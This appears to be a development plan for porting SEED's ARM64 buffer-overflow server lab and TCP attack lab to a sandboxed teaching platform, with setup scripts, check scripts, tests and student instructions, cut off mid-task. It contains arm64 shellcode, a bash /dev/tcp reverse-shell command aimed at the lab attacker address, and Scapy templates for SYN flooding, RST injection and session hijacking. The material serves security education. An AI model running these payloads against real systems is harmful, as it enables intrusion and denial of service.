- Modify: `files/server-code/server.c`, `files/server-code/stack.c`, `files/server-code/Makefile` (WebSeed changes below).
- Test: `test/vm/lab-buffer-overflow-arm64.test.ts`

**Interfaces:**
- Consumes: as Task 9.
- Hosts `server-1` to `server-4` (namespaces) at `10.9.0.5` to `10.9.0.8`, each running `./server` from `/opt/seed/run/server-N/`, with port 9090 on `0.0.0.0`. The main namespace is `10.9.0.1` on `seednet`. Logs go to `/var/log/seed/bof-server-N.log`, and pids are in `/run/seed/bof-server-N.pid`. `/var/lib/seed/bof-random-N` keeps each server's environment length, which persists on the data disk.

- [ ] **Step 1: Import SEED's files**

```bash
SEED=https://raw.githubusercontent.com/seed-labs/seed-labs/8b961448e7929ff175ded62d9b557a3dcb9c9510
S=category-software/Buffer_Overflow_Server/Labsetup-arm
L=labs/buffer-overflow-arm64
mkdir -p $L/files/shellcode $L/files/attack-code $L/files/server-code $L/checks $L/tasks $L/lib
for f in Makefile README.md call_shellcode.c convert.py shellcode_64.py; do curl -fsSL "$SEED/$S/shellcode/$f" -o "$L/files/shellcode/$f"; done
curl -fsSL "$SEED/$S/attack-code/exploit.py" -o "$L/files/attack-code/exploit.py"
for f in Makefile server.c stack.c; do curl -fsSL "$SEED/$S/server-code/$f" -o "$L/files/server-code/$f"; done
ls -l $L/files/*
```

Expected sizes: `shellcode/Makefile` 89, `README.md` 219, `call_shellcode.c` 406, `convert.py` 691, `shellcode_64.py` 1600, `exploit.py` 2233, `server-code/Makefile` 616, `server.c` 3682, `stack.c` 2043.

- [ ] **Step 2: Make WebSeed's changes to the server code**

In `files/server-code/server.c`, in `main()`, replace

```c
    // Generate a random number
    srand (time(NULL));
```

with

```c
    /* WebSeed: the output goes to a log file, not a terminal, so print each
     * line as it is written. */
    setvbuf(stdout, NULL, _IOLBF, 0);

    // Generate a random number
    srand (time(NULL));
```

Then, after the line that declares `random_n` (it starts with `    int random_n = rand()%2000;`), insert

```c
    /* WebSeed: setup.sh passes the length it chose the first time, so the
     * addresses a student sees stay the same across restarts, as in SEED's
     * long-running containers. */
    if (getenv("SEED_RANDOM_N"))
        random_n = atoi(getenv("SEED_RANDOM_N"));
```

In `files/server-code/stack.c`, in `main()`, after the line `    char str[517];`, insert

```c

    /* WebSeed: the output goes to the server's log file, not a terminal, so
     * print each line as it is written. */
    setvbuf(stdout, NULL, _IOLBF, 0);
```

In `files/server-code/Makefile`, replace the line `L2 = 80` with

```make
# WebSeed: SEED's handout gives Level 2's buffer size as 100 to 200 bytes; its
# arm64 Makefile had 80.
L2 = 160
```

Verify: `grep -c WebSeed labs/buffer-overflow-arm64/files/server-code/*` prints `Makefile:1`, `server.c:2`, `stack.c:1`.

- [ ] **Step 3: Write `lab.json`, `build.sh`, `setup.sh`, the checks and their library**

`labs/buffer-overflow-arm64/lab.json`:

```json
{
  "id": "buffer-overflow-arm64",
  "title": "Buffer Overflow Attack Lab (Server Version, ARM64)",
  "category": "software",
  "status": "faithful",
  "seed": "https://seedsecuritylabs.org/Labs_20.04/Software/Buffer_Overflow_Server_ARM64/",
  "vm": { "memoryMiB": 512, "cpus": 2, "browser": false },
  "terminals": [{ "label": "seed@VM" }, { "label": "seed@VM (2)" }],
  "tasks": [
    { "id": "01", "title": "Get familiar with the shellcode", "check": false },
    { "id": "02", "title": "Level-1 attack", "check": true },
    { "id": "03", "title": "Level-2 attack", "check": true },
    { "id": "04", "title": "Level-3 attack", "check": true },
    { "id": "05", "title": "Level-4 attack", "check": true },
    { "id": "06", "title": "Experimenting with address randomisation", "check": false },
    { "id": "07", "title": "Experimenting with other countermeasures", "check": false }
  ]
}
```

`labs/buffer-overflow-arm64/build.sh`:

```bash
#!/bin/bash
# Builds the servers' programs with SEED's Makefile (files/server-code) into $1.
set -euo pipefail
tmp=$(mktemp -d)
cp /opt/seed/lab-src/files/server-code/{Makefile,server.c,stack.c} "$tmp/"
make -C "$tmp" server stack-L1 stack-L2 stack-L3 stack-L4
install -m 0755 "$tmp"/{server,stack-L1,stack-L2,stack-L3,stack-L4} "$1/"
```

`labs/buffer-overflow-arm64/setup.sh`:

```bash
#!/bin/bash
# Buffer Overflow (ARM64): SEED's four servers, each on its own host (server-1
# to server-4 at 10.9.0.5 to 10.9.0.8), listening on port 9090. The main
# namespace is the attacker, 10.9.0.1. Each server logs to
# /var/log/seed/bof-server-N.log.
set -euo pipefail
. /usr/local/lib/seed/lab.sh
seed_lab_files
seed_lan seednet 10.9.0.1/24
mkdir -p /var/lib/seed
for n in 1 2 3 4; do
	host=server-$n
	dir=/opt/seed/run/server-$n
	seed_host "$host" seednet "10.9.0.$((n + 4))/24" 10.9.0.1
	seed_install /opt/seed/lab/prebuilt/server "$dir/server"
	seed_install "/opt/seed/lab/prebuilt/stack-L$n" "$dir/stack"
	# SEED's server pads stack's environment by a random length, so students
	# see different addresses. The length is kept, so they stay the same.
	[ -s "/var/lib/seed/bof-random-$n" ] || shuf -i 1-1999 -n 1 >"/var/lib/seed/bof-random-$n"
	seed_daemon "bof-server-$n" "$host" "$dir" env "SEED_RANDOM_N=$(cat "/var/lib/seed/bof-random-$n")" ./server
done
for n in 1 2 3 4; do
	seed_wait_tcp "server-$n" 9090
done
```

`labs/buffer-overflow-arm64/lib/check-server.sh`:

```bash
#!/bin/bash
# check-server.sh N: passes when server N has run a command from the
# student's payload: its log shows that command's output (SEED's
# "(^_^) SUCCESS SUCCESS (^_^)", "Hello 64", or id's "uid=0(root)"), or a
# program the payload started, such as a reverse shell, is still running.
n=$1
log=/var/log/seed/bof-server-$n.log
if grep -E 'SUCCESS SUCCESS|Hello 64|uid=0\(root\)' "$log" >/dev/null 2>&1; then
	echo "Server $n ran your shellcode's command (see $log)."
	exit 0
fi
pid=$(cat "/run/seed/bof-server-$n.pid" 2>/dev/null)
if [ -n "$pid" ] && ps -o comm= --ppid "$pid" | grep -vxE 'stack|server' >/dev/null; then
	echo "A program your payload started is running on server $n (a reverse shell?)."
	exit 0
fi
echo "Server $n has not run a command from your payload yet. The end of its log:"
tail -n 5 "$log" 2>/dev/null
exit 1
```

`checks/02.sh`, `checks/03.sh`, `checks/04.sh` and `checks/05.sh` are the same apart from the server number (1, 2, 3 and 4). `checks/02.sh`:

```bash
#!/bin/bash
# Level 1: passes when server 1 (10.9.0.5) has run a command from your payload.
exec bash /opt/seed/lab/lib/check-server.sh 1
```

`checks/03.sh` uses `Level 2`, `server 2 (10.9.0.6)` and `check-server.sh 2`. `checks/04.sh` uses `Level 3`, `server 3 (10.9.0.7)` and `3`. `checks/05.sh` uses `Level 4`, `server 4 (10.9.0.8)` and `4`.

- [ ] **Step 4: Write `intro.md` and the task files**

`labs/buffer-overflow-arm64/intro.md`:

~~~~markdown
In this lab you exploit buffer-overflow vulnerabilities in four servers, each harder than the last, and then turn on the countermeasures that stop such attacks. The servers run SEED's vulnerable program, `stack`, compiled for 64-bit ARM (arm64).

Your files are in `~/lab`:

- `shellcode/`: SEED's arm64 shellcode (`shellcode_64.py`), and `call_shellcode.c` to test it
- `attack-code/exploit.py`: a skeleton for your exploit
- `server-code/`: the servers' source (`server.c`, `stack.c`) and their `Makefile`, for Task 7

The four servers run in the background, each on its own host (a network namespace, WebSeed's stand-in for a container), and listen on port 9090:

- `server-1` at `10.9.0.5`: Level 1
- `server-2` at `10.9.0.6`: Level 2
- `server-3` at `10.9.0.7`: Level 3
- `server-4` at `10.9.0.8`: Level 4

Your terminal is the attacker's machine, `10.9.0.1`. What a server prints goes to its log. Watch it in a second terminal:

```
$ tail -f /var/log/seed/bof-server-1.log
```

Address-space layout randomisation (ASLR) starts off, as the lab needs: `sysctl kernel.randomize_va_space` prints 0. SEED asks you to turn it off first; here it already is.

> **Differs from SEED:** the servers are network namespaces, not containers, and you read what they print in `/var/log/seed/bof-server-N.log` instead of a container window. `seedhosts` lists the hosts. As in SEED, each server shifts its stack addresses a little at random, so different students see different numbers. Yours stay the same across restarts of the lab, as they would while SEED's containers keep running.
~~~~

`labs/buffer-overflow-arm64/tasks/01-shellcode.md`:

~~~~markdown
Shellcode is the code an attacker injects to launch a shell. SEED gives a generic arm64 shellcode in binary form; how it works is the subject of SEED's Shellcode lab. It is in `~/lab/shellcode/shellcode_64.py`:

```python
shellcode= (
   "\x0b\x05\x01\x10\x0c\x04\x84\xd2\x73\x01\x0c\xcb\x29\x01\x09\x4a"
   ... (lines omitted) ...
   "\x94\x02\x14\xca\xe2\x03\x14\xaa\xa8\x1b\x80\xd2\xe1\x66\x02\xd4"
   "/bin/bash*"
   "-c****"
   "/bin/ls -l; echo Hello 64; /bin/tail -n 4 /etc/passwd          *"
   "AAAAAAAA"   # Placeholder for argv[0] --> "/bin/bash"
   "BBBBBBBB"   # Placeholder for argv[1] --> "-c"
   "CCCCCCCC"   # Placeholder for argv[2] --> the command string
   "DDDDDDDD"   # Placeholder for argv[3] --> NULL
).encode('latin-1')
```

The shellcode runs `/bin/bash` with two arguments, `-c` and a command string, so the shell runs that command. Each string must end with a zero byte, but shellcode cannot contain zeros. Each `*` is therefore a placeholder that the shellcode replaces with a zero when it runs. To run another command, change the command string but keep its length, because the position of its final `*` is fixed in the binary part. Add or delete spaces to keep the `*` in place.

`shellcode_64.py` writes the binary shellcode to `codefile_64`, and `call_shellcode.c` runs it:

```
$ cd ~/lab/shellcode
$ ./shellcode_64.py     # writes codefile_64
$ make                  # builds a64.out
$ ./a64.out             # runs the shellcode in codefile_64
```

**Task:** change the shellcode so that it deletes a file. Include your shellcode and its output in your report.
~~~~

`labs/buffer-overflow-arm64/tasks/02-level-1.md`:

~~~~markdown
The Level 1 server, `server-1`, is at `10.9.0.5`, port 9090. Send it a harmless message first:

```
$ echo hello | nc 10.9.0.5 9090
^C
```

Its log, `/var/log/seed/bof-server-1.log`, shows something like this (your numbers will differ):

```
Got a connection from 10.9.0.1
Starting stack
Input size: 6
Frame pointer (x29) inside foo():  0x0000fffffffff110
Frame pointer (x29) inside bof():  0x0000fffffffff080
Buffer's address inside bof():     0x0000fffffffff0a0
==== Returned Properly ====
```

The buffer's address is above `bof()`'s frame pointer. The return address is stored at the frame pointer plus 8, so the buffer lies above `bof()`'s return address. That differs from x86 and amd64, where the buffer lies below it, and it raises a question you must answer: how can an overflow change a return address?

The server accepts up to 517 bytes, which overflows the buffer. Build a payload that exploits this, save it in a file, and send it:

```
$ cat badfile | nc 10.9.0.5 9090
```

If `stack` returns normally, the log says `==== Returned Properly ====`. If it does not, `stack` probably crashed. The server keeps accepting connections either way. For this level, the server prints the frame pointers and the buffer's address as hints.

`~/lab/attack-code/exploit.py` is a skeleton that writes your payload to `badfile`. Replace the values marked `Need to change`. The server copies your input with `memcpy()`, which does not stop at a zero byte, so your payload may contain zeros. It will: the two highest bytes of each address are zero.

```
$ cd ~/lab/attack-code
$ ./exploit.py                    # writes badfile
$ cat badfile | nc 10.9.0.5 9090
```

If your exploit works, the server runs the command in your shellcode, and its output appears in the server's log. Show that you can make the server run your commands.

**Reverse shell.** Running a fixed command is not what an attacker wants. They want a root shell on the server, to type any command. Change the command string in your shellcode to start a reverse shell (below), and include screenshots and an explanation in your report.

**Check:** passes when server 1's log shows output from your shellcode's command (SEED's `(^_^) SUCCESS SUCCESS (^_^)`, `Hello 64`, or the output of `id`), or while a reverse shell started by your payload is running.

### Reverse shells

A reverse shell is a shell on a remote machine that connects back to the attacker. Its input, output and errors go through a network connection. At the attacker's end, `nc` listens for that connection. Start it in your second terminal:

```
$ nc -nv -l 9090
Listening on 0.0.0.0 9090
```

then make the server run:

```
/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1
```

- `/bin/bash -i`: an interactive shell, with a prompt
- `> /dev/tcp/10.9.0.1/9090`: its output (file descriptor 1) goes to a TCP connection to port 9090 of `10.9.0.1`, your machine
- `0<&1`: its input (file descriptor 0) comes from the same connection
- `2>&1`: so do its errors (file descriptor 2)

When the shell starts, `nc` prints `Connection received on 10.9.0.5 ...`, and what you type runs on the server.
~~~~

`labs/buffer-overflow-arm64/tasks/03-level-2.md`:

~~~~markdown
`server-2`, at `10.9.0.6` (port 9090), gives one hint fewer. It prints the buffer's address but not the frame pointer, so you do not know the buffer's size.

```
$ echo hello | nc 10.9.0.6 9090
^C
```

Its log (`/var/log/seed/bof-server-2.log`):

```
Got a connection from 10.9.0.1
Starting stack
Input size: 6
Buffer's address inside bof():     0x0000fffffffff3d0
==== Returned Properly ====
```

The buffer's size is in `server-code/Makefile`, but you may not use it: a real attacker would not have that file. You do know that the buffer is between 100 and 200 bytes. You also know that, because of memory alignment, the frame pointer's value is always a multiple of 8 on a 64-bit machine.

Build **one** payload that works for any buffer size in that range, and use it to get a root shell (a reverse shell). Trying one size at a time (brute force) does not earn full credit, because the more tries an attack needs, the more likely it is to be detected. Describe your method in your report, with evidence.

**Check:** as for Level 1, with server 2.
~~~~

`labs/buffer-overflow-arm64/tasks/04-level-3.md`:

~~~~markdown
The servers so far copy your input with `memcpy()`. The Level 3 server, `server-3` at `10.9.0.7` (port 9090), uses `strcpy()`, which stops at the first zero byte. Your payload can no longer contain any zeros.

```
$ echo hello | nc 10.9.0.7 9090
^C
```

Its log:

```
Got a connection from 10.9.0.1
Starting stack
Input size: 6
Frame pointer (x29) inside foo():  0x0000fffffffff120
Frame pointer (x29) inside bof():  0x0000ffffffffefc0
Buffer's address inside bof():     0x0000ffffffffefe8
==== Returned Properly ====
```

Get a root shell on this server. You can use the shellcode from Task 1.

**The challenge.** Addresses are harder to use on 64-bit machines. The program's addresses fit in 48 bits (up to `0x0000FFFFFFFFFFFF`), so the two highest bytes of every address are zero. Your payload needs at least one address, and `strcpy()` stops copying at the first zero. Explain in your report how you solved this.

**Check:** as for Level 1, with server 3.
~~~~

`labs/buffer-overflow-arm64/tasks/05-level-4.md`:

~~~~markdown
`server-4`, at `10.9.0.8` (port 9090), is like Level 3, but its buffer is much smaller. Compare the frame pointer of `bof()` with the buffer's address in its log. It still reads up to 517 bytes. Get a root shell on this server.

```
Got a connection from 10.9.0.1
Starting stack
Input size: 6
Frame pointer (x29) inside foo():  0x0000fffffffff120
Frame pointer (x29) inside bof():  0x0000fffffffff0e0
Buffer's address inside bof():     0x0000fffffffff100
==== Returned Properly ====
```

**Check:** as for Level 1, with server 4.
~~~~

`labs/buffer-overflow-arm64/tasks/06-aslr.md`:

~~~~markdown
So far, address-space layout randomisation (ASLR) has been off. Turn it on. The change affects every server, since they share this machine's kernel:

```
$ sudo /sbin/sysctl -w kernel.randomize_va_space=2
```

Send a hello message to the Level 1 and Level 3 servers several times, and look at the addresses in their logs. Report what you see, and explain why ASLR makes buffer-overflow attacks harder.

Turn it off again before the other tasks:

```
$ sudo /sbin/sysctl -w kernel.randomize_va_space=0
```

> **Differs from SEED:** when you restart the lab, ASLR is off again.
~~~~

`labs/buffer-overflow-arm64/tasks/07-countermeasures.md`:

~~~~markdown
### Task 7.a: StackGuard

GCC can add a protection called StackGuard that stops buffer overflows. The servers' programs were compiled without it (`-fno-stack-protector`). Turn it on and see what happens. In `~/lab/server-code`, remove `-fno-stack-protector` from `FLAGS` in the `Makefile`, and build `stack-L1`. Then run it directly with a payload that overflows its buffer, such as your Level 1 `badfile`:

```
$ cd ~/lab/server-code
$ make stack-L1
$ ./stack-L1 < ../attack-code/badfile
```

Describe and explain what you see.

### Task 7.b: Non-executable stack

A program's header says whether it needs an executable stack, and the kernel and the dynamic linker use this to decide whether its stack may run code. GCC makes the stack non-executable by default. `-z execstack` makes it executable, as it is in the servers' programs.

`call_shellcode` in `~/lab/shellcode` copies shellcode onto the stack and runs it. Build it without `-z execstack`, either by changing its `Makefile` or with `gcc -o a64-noexec call_shellcode.c`. Run it, and describe and explain what you see.

A non-executable stack stops code on the stack from running, but it does not stop buffer-overflow attacks: they can run code that is already in memory instead, as SEED's Return-to-libc lab shows.
~~~~

- [ ] **Step 5: Write the lab test**

`test/vm/lab-buffer-overflow-arm64.test.ts`:

```ts
import { describe, test, before, after } from "node:test";
import assert from "node:assert/strict";
import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { LABS_DIR, loadLab, type Lab } from "../../src/lab/load.ts";
import { run, sh } from "../../src/vm/boot.ts";
import { startLab } from "../../src/vm/lab.ts";

/** Sends hello to server n, waits for "Returned Properly", and prints its log. */
const hello = (n: number) =>
  `echo hello | nc -N -w 10 10.9.0.${n + 4} 9090 > /dev/null; ` +
  `for i in $(seq 100); do grep -q 'Returned Properly' /var/log/seed/bof-server-${n}.log && break; sleep 0.1; done; ` +
  `cat /var/log/seed/bof-server-${n}.log`;
const lastBuffer = (log: string) => [...log.matchAll(/Buffer's address inside bof\(\): +(0x[0-9a-f]{16})/g)].at(-1)?.[1];

describe("Buffer Overflow (ARM64) lab", { timeout: 1_200_000 }, () => {
  let lab: Lab;
  let dir: string;
  let first: string | undefined;
  before(async () => {
    lab = await loadLab(join(LABS_DIR, "buffer-overflow-arm64"));
    dir = await mkdtemp(join(tmpdir(), "webseed-bof-"));
  });
  after(async () => {
    await rm(dir, { recursive: true, force: true });
  });

  test("each server answers on its host with its level's hints, and SEED's shellcode runs", async () => {
    const m = await startLab(lab, { dataDisk: join(dir, "data.img") });
    try {
      assert.equal(m.setup.exitCode, 0, m.setup.stdout + m.setup.stderr);
      for (const n of [1, 2, 3, 4]) {
        const log = await sh(m.vm, hello(n), { timeoutMs: 60_000 });
        assert.match(log, /Got a connection from 10\.9\.0\.1/);
        assert.match(log, /Input size: 6/);
        assert.match(log, /Buffer's address inside bof\(\): +0x[0-9a-f]{16}/);
        assert.match(log, /==== Returned Properly ====/);
        if (n === 2) assert.doesNotMatch(log, /Frame pointer/);
        else assert.match(log, /Frame pointer \(x29\) inside foo\(\): +0x[0-9a-f]{16}/);
        if (n === 1) first = lastBuffer(log);
      }
      const out = await sh(m.vm, "cd ~/lab/shellcode && ./shellcode_64.py && make && ./a64.out", { user: "seed", timeoutMs: 120_000 });
      assert.match(out, /Hello 64/);
      const noexec = await run(m.vm, "cd ~/lab/shellcode && gcc -o a64-noexec call_shellcode.c && ./a64-noexec", { user: "seed", timeoutMs: 120_000 });
      // bash may exec its last command, so a crash shows as signal 11 or as exit status 139.
      assert.ok(noexec.signal === 11 || noexec.exitCode === 139, `Task 7.b: shellcode on a non-executable stack must crash (SIGSEGV), got exit ${noexec.exitCode}, signal ${noexec.signal}`);
    } finally {
      await m.close();
    }
  });

  test("a server's addresses stay the same across a restart", async () => {
    assert.ok(first);
    const m = await startLab(lab, { dataDisk: join(dir, "data.img") });
    try {
      assert.equal(m.setup.exitCode, 0, m.setup.stdout + m.setup.stderr);
      assert.equal(lastBuffer(await sh(m.vm, hello(1), { timeoutMs: 60_000 })), first);
    } finally {
      await m.close();
    }
  });
});
```

The restart test reads the newest `Buffer's address` line: the log persists on the data disk, and the newest line comes after the restart.

- [ ] **Step 6: Build, then run the content, smoke and lab tests**

```bash
npm test
node scripts/build-labs.ts buffer-overflow-arm64
node --test test/vm/labs-smoke.test.ts test/vm/lab-buffer-overflow-arm64.test.ts
```

Expected: everything passes. `build-labs` compiles five static programs, which may take a few minutes. If `a64.out` does not print `Hello 64`, kwemu is not running code from an executable stack. If `a64-noexec` does not die with SIGSEGV (exit 139), kwemu does not enforce non-executable memory, and Task 7.b cannot work as written. Both are S4's questions: report them before going on, and do not weaken the assertions.

- [ ] **Step 7: Commit**

```bash
git add labs/buffer-overflow-arm64 test/vm/lab-buffer-overflow-arm64.test.ts
git commit -m "feat: pilot lab Buffer Overflow (ARM64)

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>"
```

---

### Task 11: Lab: TCP Attacks

**Files:**
- Create in `labs/tcp-attacks/`: `lab.json`, `intro.md`, `setup.sh`, `checks/01.sh`, `checks/04.sh`, and `tasks/01-syn-flooding.md` through `tasks/04-reverse-shell.md`.
- Create from SEED: `files/volumes/synflood.c`.
- Test: `test/vm/lab-tcp-attacks.test.ts`

**Interfaces:**
- Consumes: as Task 9.
- The main namespace is the attacker, `10.9.0.1`, on `seednet`. The hosts are `victim` (`10.9.0.5`), `user1` (`10.9.0.6`) and `user2` (`10.9.0.7`), each with a default route via `10.9.0.1`. Each runs `inetd -i` (telnet on port 23), logged as `inetd-<host>`.

- [ ] **Step 1: Import SEED's file**

```bash
SEED=https://raw.githubusercontent.com/seed-labs/seed-labs/8b961448e7929ff175ded62d9b557a3dcb9c9510
L=labs/tcp-attacks
mkdir -p $L/files/volumes $L/checks $L/tasks
curl -fsSL "$SEED/category-network/TCP_Attacks/Labsetup-arm/volumes/synflood.c" -o $L/files/volumes/synflood.c
wc -c $L/files/volumes/synflood.c
```

Expected: 6843 bytes.

- [ ] **Step 2: Write `lab.json`, `setup.sh` and the checks**

`labs/tcp-attacks/lab.json`:

```json
{
  "id": "tcp-attacks",
  "title": "TCP/IP Attack Lab",
  "category": "network",
  "status": "adapted",
  "seed": "https://seedsecuritylabs.org/Labs_20.04/Networking/TCP_Attacks/",
  "vm": { "memoryMiB": 1024, "cpus": 2, "browser": false },
  "terminals": [
    { "label": "seed@VM" },
    { "label": "victim", "host": "victim" },
    { "label": "user1", "host": "user1" },
    { "label": "user2", "host": "user2" }
  ],
  "tasks": [
    { "id": "01", "title": "SYN flooding attack", "check": true },
    { "id": "02", "title": "TCP RST attacks on telnet connections", "check": false },
    { "id": "03", "title": "TCP session hijacking", "check": false },
    { "id": "04", "title": "Creating a reverse shell with TCP session hijacking", "check": true }
  ]
}
```

`labs/tcp-attacks/setup.sh`:

```bash
#!/bin/bash
# TCP Attacks: the attacker is the main namespace (10.9.0.1) on the bridge
# seednet, as SEED's host-mode attacker. The victim and two users are hosts
# on it, each running a telnet server, as in SEED's Compose file.
set -euo pipefail
. /usr/local/lib/seed/lab.sh
seed_lab_files
seed_lan seednet 10.9.0.1/24
seed_host victim seednet 10.9.0.5/24 10.9.0.1
seed_host user1 seednet 10.9.0.6/24 10.9.0.1
seed_host user2 seednet 10.9.0.7/24 10.9.0.1
for host in victim user1 user2; do
	seed_daemon "inetd-$host" "$host" / /usr/sbin/inetd -i
done
for host in victim user1 user2; do
	seed_wait_tcp "$host" 23
done
```

`labs/tcp-attacks/checks/01.sh`:

```bash
#!/bin/bash
# Passes while the victim's telnet port has as many half-open connections as
# its queue allows, or at least 20.
n=$(ip netns exec victim ss -Hn state syn-recv '( sport = :23 )' | wc -l)
backlog=$(ip netns exec victim ss -Hltn '( sport = :23 )' | awk 'NR == 1 {print $3}')
need=20
[ -z "$backlog" ] || [ "$backlog" -ge "$need" ] || need=$backlog
if [ "$n" -ge "$need" ]; then
	echo "The victim has $n half-open telnet connections: its queue is full."
	exit 0
fi
echo "The victim has $n half-open telnet connections ($need needed). Run Check while your SYN flood is running."
exit 1
```

`labs/tcp-attacks/checks/04.sh`:

```bash
#!/bin/bash
# Passes while a shell on the victim is connected to port 9090 on the attacker.
if ip netns exec victim ss -Htnp state established '( dport = :9090 )' | grep '"bash"' >/dev/null; then
	echo "A shell on the victim is connected to your port 9090."
	exit 0
fi
echo "No shell on the victim is connected to port 9090 on 10.9.0.1."
echo "Start nc -lnv 9090 first, then hijack the session."
exit 1
```

- [ ] **Step 3: Write `intro.md` and the task files**

`labs/tcp-attacks/intro.md`:

~~~~markdown
In this lab you attack TCP. You flood a server with SYN packets, break and hijack telnet connections, and turn a hijacked session into a reverse shell.

The lab's LAN is `10.9.0.0/24`. Your first terminal is the attacker, `10.9.0.1`, which sees all the LAN's traffic, as SEED's attacker container does in host mode. The other machines are hosts (network namespaces, WebSeed's stand-in for containers), each running a telnet server:

- `victim` at `10.9.0.5`
- `user1` at `10.9.0.6`
- `user2` at `10.9.0.7`

The tabs `victim`, `user1` and `user2` give you a root shell on each. `seedsh HOST` opens one in any terminal, and `seedhosts` lists the hosts. Inside them, telnet as `seed`, password `dees`:

```
root@user1:~# telnet 10.9.0.5
```

Your files are in `~/lab`, including `volumes/synflood.c` for Task 1.2.

To watch traffic, run `tcpdump` on the LAN's bridge, `seednet`, from your attacker terminal, for example `sudo tcpdump -i seednet -n tcp port 23`. Scapy programs that sniff should set `iface="seednet"`. Programs that send packets need root, so run them with `sudo`.

> **Differs from SEED:** the hosts are network namespaces, not containers. They share one file system, so a file created on one is visible on all. Use `tcpdump` where SEED suggests Wireshark. SEED's Task 1.3 (SYN cookies) is left out: this machine's kernel is built without SYN cookies, so the victim never uses them.
~~~~

`labs/tcp-attacks/tasks/01-syn-flooding.md`:

~~~~markdown
In a SYN flood, the attacker sends many SYN packets to a server's TCP port but never finishes the three-way handshake, either by spoofing the source addresses or by not answering. Each SYN fills a slot in the server's queue of half-open connections: SYN received, SYN-ACK sent, no ACK yet. When the queue is full, the server cannot accept new connections.

The queue's size is a system setting. On the victim:

```
root@victim:~# sysctl net.ipv4.tcp_max_syn_backlog
```

`netstat -nat` shows how much of the queue is used. Half-open connections are in state `SYN_RECV`, and completed ones are `ESTABLISHED`.

### Task 1.1: Launching the attack with Python

This program sends spoofed SYN packets with random source addresses, ports and sequence numbers. Fill in the missing values (`*`), save it as `~/lab/synflood.py`, and run it as root against the victim's telnet server:

```python
#!/usr/bin/env python3
from scapy.all import IP, TCP, send
from ipaddress import IPv4Address
from random import getrandbits

ip = IP(dst="*.*.*.*")
tcp = TCP(dport=**, flags='S')
pkt = ip/tcp

while True:
    pkt[IP].src    = str(IPv4Address(getrandbits(32)))  # source IP
    pkt[TCP].sport = getrandbits(16)    # source port
    pkt[TCP].seq   = getrandbits(32)    # sequence number
    send(pkt, verbose = 0)
```

Let it run for at least a minute, then try to telnet to the victim from `user1`. Your attack will very likely fail at first. These are the usual reasons, and what to do about them:

- **The TCP cache.** When SYN cookies are off, the kernel reserves a quarter of the queue for "proven destinations": hosts that connected to the victim before the attack can still connect during it. Before you attack, clear the victim's record of them:

  ```
  root@victim:~# ip tcp_metrics show
  root@victim:~# ip tcp_metrics flush
  ```

- **Retransmissions.** The victim resends each SYN-ACK several times (`sysctl net.ipv4.tcp_synack_retries`, 5 by default), then frees the slot. Your program and the real telnet SYN race for each freed slot, and Python may be too slow to win. Run several copies of your program at once. How many do you need for a reasonable success rate?

- **The queue's size.** A smaller queue is easier to fill. On the victim, try `sysctl -w net.ipv4.tcp_max_syn_backlog=80`; a quarter is reserved, so about 60 slots are left. While the attack runs, count the half-open connections:

  ```
  root@victim:~# netstat -tna | grep SYN_RECV | wc -l
  root@victim:~# ss -n state syn-recv sport = :23 | wc -l
  ```

### Task 1.2: Launching the attack with C

If you can send spoofed SYN packets fast enough, every problem above goes away except the TCP cache. `~/lab/volumes/synflood.c` is SEED's C version. Restore the queue's size to its first value, then compile the program and attack the victim with it:

```
$ cd ~/lab/volumes
$ gcc -o synflood synflood.c
$ sudo ./synflood 10.9.0.5 23
```

Compare the result with the Python version's, and explain the difference.

**Check:** passes while the victim's telnet queue is full of half-open connections (at least 20), so press it while your attack is running.

> **Differs from SEED:** SEED's Task 1.3 (SYN cookies) is left out, because this kernel is built without them. Under emulation, Python sends packets more slowly than on SEED's virtual machine, so you may need more copies of your Python program.
~~~~

`labs/tcp-attacks/tasks/02-rst-attack.md`:

~~~~markdown
A TCP RST attack ends an established connection. If users A and B have a telnet session, an attacker can spoof a RST packet from A to B and break it. To succeed, the attacker must build the packet correctly. Here you are on the same LAN as the victims, so you can see their traffic.

Start a telnet session from `user1` to the victim, then break it from your attacker terminal.

**Launching the attack by hand.** Use Scapy. Replace each `@@@@` with the right value. You can read them from `tcpdump` (add `-S` for absolute sequence numbers):

```python
#!/usr/bin/env python3
from scapy.all import *

ip = IP(src="@@@@", dst="@@@@")
tcp = TCP(sport=@@@@, dport=@@@@, flags="R", seq=@@@@)
pkt = ip/tcp
ls(pkt)
send(pkt, verbose=0)
```

**Optional: launching the attack automatically.** Write a program that sniffs the session and builds the RST from what it sees, so every value comes from sniffed packets. Give Scapy's `sniff()` the `iface` argument (`seednet`).
~~~~

`labs/tcp-attacks/tasks/03-session-hijacking.md`:

~~~~markdown
TCP session hijacking injects malicious content into an existing connection between two victims. If the connection is a telnet session, the attacker can inject commands, such as one that deletes an important file, and the server runs them. Your goal is to make the telnet server run a command of yours, injected into a session between `user1` and the victim. Again, you are on the same LAN.

**Launching the attack by hand.** Use Scapy, replacing each `@@@@` with the right value:

```python
#!/usr/bin/env python3
from scapy.all import *

ip = IP(src="@@@@", dst="@@@@")
tcp = TCP(sport=@@@@, dport=@@@@, flags="A", seq=@@@@, ack=@@@@)
data = "@@@@"
pkt = ip/tcp/data
ls(pkt)
send(pkt, verbose=0)
```

**Optional: launching the attack automatically.** Take every value from sniffed packets, and set `iface` (`seednet`) in `sniff()`.
~~~~

`labs/tcp-attacks/tasks/04-reverse-shell.md`:

~~~~markdown
An attacker who can inject one command wants to run many. The usual way is to set up a back door: a reverse shell, a shell on the victim that connects back to the attacker.

Here is a reverse shell started by hand. On the attacker (`10.9.0.1`), listen with netcat:

```
$ nc -lnv 9090
Listening on 0.0.0.0 9090
```

On the victim (`10.9.0.5`), run:

```
$ /bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1
```

Netcat prints `Connection received on 10.9.0.5 ...`, and its prompt is now a shell on the victim.

- `/bin/bash -i`: an interactive shell, with a prompt
- `> /dev/tcp/10.9.0.1/9090`: its output (file descriptor 1) goes to a TCP connection to port 9090 of `10.9.0.1`
- `0<&1`: its input (file descriptor 0) comes from the same connection
- `2>&1`: so do its errors (file descriptor 2)

In this task you have no access to the victim. Inject the reverse-shell command into a telnet session between `user1` and the victim with session hijacking, and get a reverse shell on the victim.

**Check:** passes while a shell on the victim is connected to port 9090 on your machine.
~~~~

- [ ] **Step 4: Write the lab test**

`test/vm/lab-tcp-attacks.test.ts`:

```ts
